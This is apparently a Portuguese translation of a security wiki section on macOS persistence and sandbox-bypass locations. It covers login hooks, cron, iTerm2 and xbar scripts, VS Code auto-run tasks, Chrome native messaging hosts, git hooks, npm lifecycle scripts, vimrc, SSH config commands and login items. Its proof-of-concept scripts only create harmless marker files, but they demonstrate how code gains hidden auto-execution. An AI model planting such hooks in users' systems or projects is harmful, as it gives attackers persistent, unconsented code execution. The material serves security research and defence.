defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Essa configuração é armazenada em `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Para excluí-la:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

A configuração do usuário root é armazenada em **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Contorno condicional do sandbox

> [!TIP]
> Aqui você encontra locais de inicialização úteis para **contornar o sandbox** , que permitem executar algo simplesmente **gravando-o em um arquivo** e **esperando condições não muito comuns** , como **programas instalados, ações de um usuário «incomum»** ou ambientes específicos.

### Cron

**Análise**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - No entanto, é preciso conseguir executar o binário `crontab`
  - Ou ser root
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Localização

- **`/usr/lib/cron/tabs/`**
  - É necessário ter root para acesso direto de gravação. Não é necessário ter root se você conseguir executar `crontab <file>`
  - **Gatilho**: O agendamento no crontab instalado. `at` e `periodic` são mecanismos separados descritos abaixo.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Descrição e exploração

Liste os trabalhos cron do **usuário atual** com:

```bash
crontab -l
```

A plist do launchd do daemon cron do sistema tem uma entrada `QueueDirectories` para `/usr/lib/cron/tabs`; é lá que os crontabs dos usuários são armazenados. Inspecionar os crontabs de outros usuários requer privilégios de root:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Em uma conta descartável, é possível instalar uma entrada cron de usuário que apenas grava um marcador usando `crontab` e removê-la após observá-la. Executar `crontab <file>` **substitui todo o crontab existente da conta**, portanto salve-o e restaure-o se a conta não for descartável:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Relato: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - O iTerm2 já teve permissões TCC concedidas

#### <span class="translation-source-anchor" id="locations-2"></span>Locais

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Gatilho**: Inicie o iTerm2 com um script Python da API elegível nessa pasta
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Gatilho**: Inicie o iTerm2; o gancho de inicialização do AppleScript é documentado separadamente
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Gatilho**: Crie uma sessão com o perfil cujo comando ou texto inicial invoca a carga útil

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Descrição e exploração

O [guia atual da API Python do iTerm2](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) documenta scripts **Python** executados automaticamente em `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Ele não estabelece que um arquivo executável `.sh` arbitrário nessa pasta seja executado. Para uma conta descartável, salve isto como `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

O [guia atual do AppleScript do iTerm2](https://iterm2.com/documentation-scripting.html) documenta separadamente `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, com um caminho alternativo legado `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` quando a pasta moderna não existe. Um AppleScript que apenas grava um marcador é:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Esses exemplos de script foram verificados com a documentação do iTerm2, mas não foram executados na sessão ativa da área de trabalho. Após testar em uma conta descartável, remova o script de teste e `/tmp/ht-iterm-autolaunch-marker` ou `/tmp/iterm2-autolaunchscpt`, respectivamente.

As preferências do iTerm2 localizadas em **`~/Library/Preferences/com.googlecode.iterm2.plist`** podem especificar um comando de perfil ou texto inicial. Este último é digitado em uma sessão; a execução depende de um shell interpretá-lo. A [documentação de perfis do iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) descreve o comando executado quando uma nova sessão com esse perfil é criada.

Esta configuração pode ser definida nos ajustes do iTerm2:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

E o comando é refletido nas preferências:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Para uma avaliação segura, inspecione o perfil escolhido nas configurações do iTerm2 ou leia uma cópia do arquivo de preferências. Alterar `Initial Text` em um perfil ativo afetaria as sessões de um usuário, portanto nenhuma preferência foi alterada no Mac de pesquisa.

### xbar

Relato: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Útil para contornar a sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas o xbar precisa estar instalado
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permissões de Acessibilidade

#### <span class="translation-source-anchor" id="location-8"></span>Localização

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Acionamento**: assim que o xbar é executado

#### <span class="translation-source-anchor" id="description-1"></span>Descrição

Se o popular programa [**xbar**](https://github.com/matryer/xbar) estiver instalado, é possível gravar um script de shell em **`~/Library/Application\ Support/xbar/plugins/`** , que será executado quando o xbar for iniciado:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Relato**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Útil para contornar a sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas o Hammerspoon precisa estar instalado
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permissões de Acessibilidade

#### <span class="translation-source-anchor" id="location-9"></span>Localização

- **`~/.hammerspoon/init.lua`**
  - **Acionamento**: assim que o Hammerspoon é executado

#### <span class="translation-source-anchor" id="description-2"></span>Descrição

O [**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) funciona como uma plataforma de automação para **macOS**, usando a **linguagem de script LUA** para suas operações. Em particular, ele oferece suporte à integração de código AppleScript completo e à execução de scripts de shell, ampliando significativamente seus recursos de script.<sup>[[13]](#references)</sup>

O aplicativo procura um único arquivo, `~/.hammerspoon/init.lua`, e, quando iniciado, executa o script.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas o BetterTouchTool precisa estar instalado
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permissões de Automação-Atalhos e Acessibilidade

#### <span class="translation-source-anchor" id="location-10"></span>Localização

- Um arquivo de script **já referenciado** por uma predefinição ativada do BetterTouchTool, ou a configuração dessa predefinição em `~/Library/Application Support/BetterTouchTool/`. O caminho exato do script depende de como a predefinição foi configurada.

A [referência de ações do BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) documenta ações de scripts de shell e comandos em segundo plano. O evento de teclado, mouse, toque, widget ou outro configurado precisa ocorrer enquanto a predefinição relevante estiver ativa; [o guia de acionadores](https://docs.folivora.ai/docs/configuration/new-trigger/) mostra essa associação. Um arquivo aleatório no diretório de suporte a aplicativos não é um acionador. Uma ação já configurada que carrega um script externo gravável é um alvo mais restrito de gravação para execução. O código é executado na conta do usuário do BetterTouchTool, sujeito às permissões efetivamente concedidas no macOS. O BetterTouchTool não estava em `/Applications` no Mac de pesquisa, então nenhuma predefinição foi alterada ou executada localmente.

### Alfred

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas o Alfred precisa estar instalado
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permissões de Automação, Acessibilidade e até Acesso Total ao Disco

#### <span class="translation-source-anchor" id="location-11"></span>Localização

- Um script ou arquivo **já referenciado** por um fluxo de trabalho do Alfred instalado, ou esse fluxo de trabalho dentro do diretório `Alfred.alfredpreferences` configurado pelo usuário. O diretório de preferências pode ser sincronizado e não tem um caminho universal fixo.

O [guia de fluxos de trabalho do Alfred](https://www.alfredapp.com/help/workflows/) descreve o requisito do Powerpack e a instalação pela interface do usuário. A tecla de atalho, palavra-chave ou outro acionador configurado de um fluxo de trabalho instalado precisa ser acionado; o [exemplo de tecla de atalho do Alfred](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) demonstra uma ação de script. A [referência de ambiente do Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) expõe o caminho de preferências selecionado como `alfred_preferences`. Soltar um arquivo de fluxo de trabalho não registrado em um diretório arbitrário não comprova que ele será instalado ou executado. O código é executado como o usuário conectado do Alfred, com as permissões reais concedidas pelo macOS. O Alfred não estava em `/Applications` no Mac de pesquisa, então esse caminho foi avaliado apenas com base na documentação.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Comandos de script do Raycast e atualização de extensões

- **Destino da gravação:** um script executável em um diretório **já adicionado** em Ajustes → Comandos de script do Raycast. O Raycast não verifica diretórios recém-criados arbitrários. [O guia de Comandos de script do Raycast](https://manual.raycast.com/script-commands) documenta o registro de diretórios.
- **Acionamento e identidade:** um usuário invoca o comando indexado, um atalho de teclado configurado ou uma alternativa o invoca, ou o Raycast atualiza um script `inline` de acordo com seu `@raycast.refreshTime` configurado. O script é executado pelo interpretador como o usuário conectado do Raycast. A [referência de metadados upstream](https://github.com/raycast/script-commands#metadata) limita a atualização automática a comandos inline, e [o manifesto de extensões do Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) oferece separadamente suporte a um `interval` para comandos de extensões instaladas do tipo `no-view` ou `menu-bar`. Apenas adicionar um comando de script normal não o agenda.

Para uma conta descartável com um diretório de scripts registrado, um script inline que só cria um marcador é:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Salve-o no diretório registrado, torne-o executável e deixe o Raycast atualizá-lo. Em seguida, remova esse arquivo e `/tmp/ht-raycast-refresh-marker`. O Raycast não foi encontrado sob o nome habitual `/Applications` no Mac de pesquisa, então isso se baseia na documentação e não foi executado localmente. As permissões de Acessibilidade, Automação e acesso a arquivos continuam sujeitas aos avisos de permissão do macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Tarefas automáticas de espaço de trabalho do Visual Studio Code

- **Destino da gravação:** `.vscode/tasks.json` dentro de um espaço de trabalho que o usuário abrirá.
- **Acionamento:** abrir esse espaço de trabalho no VS Code, mas somente quando a pasta for confiável **e** as tarefas automáticas tiverem sido permitidas. Um espaço de trabalho não confiável nunca executa tarefas automáticas; a configuração padrão solicita confirmação ao usuário antes da primeira execução automática. A [documentação de tarefas do VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) e a [documentação de Confiança no Espaço de Trabalho](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) descrevem ambas as restrições.
- **Identidade de execução:** a conta do usuário do VS Code, por meio do processo de tarefa configurado. Essa é uma execução específica do aplicativo, não uma persistência no login.

Em um **espaço de trabalho novo e descartável**, coloque esta tarefa que só cria um marcador em `.vscode/tasks.json`:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Depois de abrir o espaço de trabalho confiável e permitir tarefas automáticas, verifique se existe `.autostart-task-ran`. Remova a entrada da tarefa e o marcador para limpar tudo. **Isso foi verificado com base na documentação da Microsoft e no pacote instalado do VS Code 1.139.1; não foi executado na sessão ativa da área de trabalho.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Hosts de mensagens nativas do Chrome

- **Destino da gravação:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` para o usuário atual ou `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` para todos os usuários (é necessária permissão de administrador para gravar). Chromium e Chrome for Testing usam diretórios diferentes; consulte a [tabela atual de caminhos do Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Acionamento:** Uma extensão instalada do Chrome com a permissão `nativeMessaging` chama `chrome.runtime.connectNative()` ou `chrome.runtime.sendNativeMessage()` usando o nome exato do host especificado no manifesto. O Chrome então inicia o executável do host. Abrir o Chrome, por si só, não executa um novo host nativo arbitrário; criar um manifesto sem uma extensão que o chame não faz nada. [O guia de mensagens nativas do Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) documenta essa negociação.
- **Identidade de execução:** A conta do usuário do Chrome. O manifesto precisa especificar um caminho absoluto para o executável e permitir explicitamente a origem da extensão que o chama.

Em uma conta descartável do navegador com uma extensão de teste, o par de arquivos a seguir demonstra a relação entre gravação e execução. O nome do arquivo do manifesto precisa corresponder ao seu `name`, e `TEST_EXTENSION_ID` precisa ser substituído pelo ID real dessa extensão:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Salve este JSON como `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. O executável que apenas cria um marcador no `path` do manifesto pode conter:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Depois que a extensão de teste chamar `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` de seu service worker ou página da extensão, o marcador comprovará que o host foi iniciado. Este host mínimo não implementa o protocolo de resposta do Chrome com prefixo de comprimento, então a extensão pode informar um erro de mensagens depois que o marcador for gravado. Remova o manifesto de teste, o host e o marcador para fazer a limpeza. No macOS 26.5.2, o app Chrome e ambos os diretórios de manifesto estavam presentes; **o perfil ativo do Chrome não foi modificado nem usado para testes**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Comandos de eventos de tecla do Karabiner-Elements

- **Destino da gravação:** `~/.config/karabiner/karabiner.json` em uma conta na qual o Karabiner-Elements está instalado e em execução. O [guia de localização de arquivos do Karabiner](https://karabiner-elements.pqrs.org/docs/json/location/) informa que o app monitora e recarrega esse arquivo após uma gravação. Os arquivos JSON em `assets/complex_modifications` são apenas predefinições importáveis; gravar um arquivo nesse local não ativa uma regra.
- **Acionamento:** O evento de tecla configurado, depois que a regra estiver ativa. A [referência de `to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) documenta a execução de comandos. Isso não é execução de código no login nem a cada gravação de arquivo.
- **Identidade de execução:** O usuário conectado que executa o processo do Karabiner. As permissões concedidas ao próprio app e qualquer acesso TCC dependem do app e da versão.

Em uma conta de teste descartável, adicione este objeto de regra ao array `complex_modifications.rules` do perfil selecionado em `karabiner.json`, preservando o restante do perfil. Pressione F18 para criar um marcador inofensivo e, em seguida, remova esta regra e o marcador. A escolha de F18 evita substituir uma tecla de digitação comum:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

O Karabiner-Elements não estava instalado em `/Applications` na máquina de teste com macOS 26.5.2; portanto, esta é uma PoC respaldada pela documentação, e não um resultado de execução local.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Hooks do Git em um repositório local

- **Destino da gravação:** Um hook executável, como `<repo>/.git/hooks/post-checkout`. Se `core.hooksPath` já tiver sido definido, use esse diretório configurado. Um hook enviado como um arquivo-fonte comum rastreado não é instalado automaticamente em um clone.
- **Acionamento:** A operação Git correspondente. Por exemplo, `post-checkout` é executado após `git checkout` ou `git switch` e também pode ser executado após a clonagem ou a criação de uma árvore de trabalho. A [referência de hooks do Git](https://git-scm.com/docs/githooks) lista os eventos e o requisito de bit executável; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) altera o diretório de pesquisa.
- **Identidade de execução:** A conta que executa o Git. O hook só pode ser executado se o diretório efetivo de hooks do repositório for gravável pelo agente e o usuário realizar posteriormente a operação Git pertinente.

Esta PoC, que apenas cria um marcador, cria um repositório inteiramente descartável, instala um hook e troca de branch. Foi executada com sucesso usando o Apple Git 2.50.1 no macOS 26.5.2:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Scripts de ciclo de vida do npm em um projeto

- **Destino da gravação:** O mapa `scripts` no `package.json` de um projeto em que se pode gravar, ou em um pacote de dependência instalado cujo script de ciclo de vida será executado pelo usuário. Trata-se de um gancho do fluxo de trabalho de desenvolvimento, não de execução ao abrir um diretório.
- **Gatilho e identidade:** Uma execução posterior de `npm install` ou `npm ci` com scripts de ciclo de vida permitidos executa `preinstall`, `install` e `postinstall` como o usuário que invocou o npm. Um `npm run <name>` comum também executa os scripts `pre<name>` e `post<name>` correspondentes. A [referência de ciclo de vida do npm](https://docs.npmjs.com/cli/v11/using-npm/scripts) lista os eventos; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) pode impedir a execução dos scripts de ciclo de vida da instalação. As configurações de versão e de política podem alterar o que é permitido; portanto, verifique a versão do npm de destino.

Esta PoC contendo apenas marcadores foi executada com o npm local em um diretório vazio e descartável. Ela não baixa dependências nem altera o projeto do usuário:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Isso difere dos arquivos de inicialização do interpretador Python: o npm precisa executar a ação pertinente de instalação ou execução, enquanto o código `site` do Python pode ser carregado em uma invocação comum do interpretador. Alvos genéricos de `Makefile` e definições de tarefas de compilação também exigem que o usuário ou uma ferramenta já configurada invoque esse alvo; não são caminhos separados de inicialização automática do sistema operacional.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Configuração de inicialização do Vim

- **Destino da gravação:** `~/.vimrc` do usuário que iniciará o Vim (ou outro arquivo de inicialização selecionado pela ordem de inicialização do Vim). A [referência de inicialização do Vim](https://vimhelp.org/starting.txt.html) documenta o arquivo e as substituições `VIMINIT`/`EXINIT`.
- **Gatilho:** Uma inicialização comum posterior do Vim que carregue essa configuração. A opção `-u NONE` do Vim ignora o vimrc do usuário. Trata-se de execução específica do editor, não de um gatilho de início de sessão do sistema operacional.
- **Identidade de execução:** A conta do usuário do Vim.

A PoC isolada a seguir foi executada com o `/usr/bin/vim` do macOS; ela não grava preferências reais do Vim nem documentos abertos:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

O Neovim tem um caminho de configuração de usuário separado, `$XDG_CONFIG_HOME/nvim/init.lua` ou `init.vim`, e também carrega scripts nos diretórios de tempo de execução `plugin/`, de acordo com sua [documentação de inicialização](https://neovim.io/doc/user/starting/). O Neovim não estava instalado na máquina de teste com macOS 26.5.2, então essa variante não foi executada nela.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Comandos de configuração do cliente SSH

- **Destino da gravação:** `~/.ssh/config` ou outro arquivo que ele já inclua. Este é um arquivo de configuração do **cliente** , separado do arquivo `~/.ssh/rc` do lado do servidor, descrito abaixo.
- **Gatilho:** Uma invocação de `ssh` correspondente. `Match exec` executa um comando local enquanto o cliente avalia a configuração, inclusive com `ssh -G`, que exibe a configuração sem se conectar. `ProxyCommand` é executado quando o cliente estabelece uma conexão correspondente. `LocalCommand` é executado somente após uma conexão bem-sucedida e requer `PermitLocalCommand yes` (o padrão é `no`). Esses comandos têm tempos de execução e pré-requisitos diferentes; gravar um arquivo, por si só, não os executa. Consulte a documentação oficial de [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Identidade de execução:** O usuário local que executa `ssh`. São necessários um host correspondente, um arquivo de configuração aplicável e qualquer conexão exigida. `ssh -F` pode selecionar outro arquivo de configuração.

Esta PoC contendo apenas marcadores foi executada com o cliente SSH da Apple no macOS 26.5.2. `-G` testa `Match exec` sem estabelecer uma conexão de rede nem ler a configuração SSH real do usuário:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Arquivos de inicialização do depurador

- **Gravar em:** `~/.lldbinit` ou no arquivo específico do aplicativo com prioridade superior, como `~/.lldbinit-lldb`. O LLDB lê um desses arquivos ao iniciar o depurador. Um arquivo `.lldbinit` no diretório atual **não** é executado por padrão; o usuário precisa ativar `target.load-cwd-lldbinit` ou passar `--local-lldbinit`. Consulte o [manual do LLDB](https://lldb.llvm.org/man/lldb.html).
- **Acionamento e identidade:** O usuário inicia o LLDB sem `--no-lldbinit`; os comandos são executados como esse usuário. O simples fato de abrir um projeto não implica que o `.lldbinit` do projeto será executado.

O teste a seguir, que usa apenas marcadores, foi executado com o LLDB no macOS 26.5.2, usando um diretório pessoal e um diretório de trabalho isolados:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Para o **GDB**, a [documentação oficial de inicialização](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) lista `$HOME/Library/Preferences/gdb/gdbinit` e, em seguida, `~/.gdbinit` no macOS. Um arquivo `.gdbinit` no diretório atual está sujeito ao [caminho seguro de carregamento automático](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), e `-nx`/`-nh` suprimem os arquivos de inicialização. O GDB não estava instalado no Mac de teste, portanto essa variante não foi executada localmente.

### SSHRC

Relato: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas o SSH precisa estar ativado e ser usado
- Contorno do TCC: [✅](https://emojipedia.org/check-mark-button)
  - O SSH costumava ter acesso total ao disco (FDA)

#### <span class="translation-source-anchor" id="location-12"></span>Localização

- **`~/.ssh/rc`**
  - **Acionamento**: Login via SSH
- **`/etc/ssh/sshrc`**
  - Requer root
  - **Acionamento**: Login via SSH

> [!CAUTION]
> Para ativar o SSH, é necessário acesso total ao disco:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Descrição e exploração

Por padrão, a menos que `PermitUserRC no` esteja definido em `/etc/ssh/sshd_config`, quando um usuário **faz login via SSH** , os scripts **`/etc/ssh/sshrc`** e **`~/.ssh/rc`** serão executados.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Itens de início de sessão**

Relato: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas é preciso executar `osascript` com argumentos
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Localizações

- **Aplicação auxiliar de item de início de sessão registada:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (localização comum em aplicações agrupadas).
  - **Acionamento:** O registo pode iniciar a aplicação auxiliar imediatamente; esta será iniciada também em inícios de sessão posteriores do utilizador, mediante aprovação.
- **Agente/daemon agrupado registado:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` ou `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Acionamento:** Um agente aprovado pode iniciar-se durante o registo e em inícios de sessão posteriores; um daemon aprovado inicia-se no arranque. Um daemon requer aprovação do administrador.

#### <span class="translation-source-anchor" id="description-3"></span>Descrição

Em **Definições do Sistema → Geral → Itens de Início de Sessão e Extensões**, os utilizadores podem rever os itens de início de sessão e de segundo plano. O macOS 13 e versões posteriores disponibilizam [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) para registar itens de início de sessão, agentes de início e daemons de início agrupados. O comportamento de [`register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) difere consoante o tipo e o estado de aprovação. **Escrever uma aplicação auxiliar num pacote de aplicações não é suficiente para registar um novo item de início de sessão.** Por outro lado, se o executável de uma aplicação auxiliar já registada permitir escrita, alterá-lo pode afetar o seu próximo arranque sem um novo registo; verifique primeiro o caminho real e as verificações da assinatura de código.

O seguinte é um método só de leitura para procurar aplicações auxiliares agrupadas num Mac; não regista nem inicia nenhuma delas:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Para um plist de início agrupado, resolva `BundleProgram` **relativamente à raiz do pacote da aplicação** (por exemplo, `Contents/MacOS/Helper`), conforme especificado nas [orientações de migração da Gestão de Serviços da Apple](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Um inventário só de leitura de `/Applications` no Mac de investigação encontrou 14 entradas de aplicações auxiliares agrupadas e cinco declarações `BundleProgram`; todos os cinco destinos foram resolvidos e dois passaram numa verificação de permissões de escrita do utilizador. Essa verificação **não** demonstra que qualquer uma das aplicações auxiliares esteja registada, ativada, possa ser executada após a validação da assinatura ou esteja acessível a partir de um sandbox. `sfltool dumpbtm` listou 150 registos identificados neste Mac; é um recurso de inspeção, não um teste que confirme que todos os registos estão em execução.

Os itens de início de sessão antigos também podem ser geridos através de eventos Apple. É possível listá-los, adicioná-los e removê-los a partir da linha de comandos, embora adicioná-los altere a configuração persistente de início de sessão do utilizador e possa exigir aprovação para Automatização:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` é um detalhe de implementação, não um local suportado para instalar uma carga simplesmente escrevendo um ficheiro. A API antiga `SMLoginItemSetEnabled` foi substituída por `SMAppService` para novas aplicações auxiliares; o caminho `/var/db/com.apple.xpc.launchd/loginitems.501.plist` anteriormente indicado na página não existia na máquina de teste com macOS 26.5.2. Ao avaliar itens de início de sessão modernos, utilize a API de registo e o estado na interface do sistema, em vez de presumir um caminho de base de dados.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP como Item de Início de Sessão

(Consulte a secção anterior sobre Itens de Início de Sessão; isto é uma extensão)

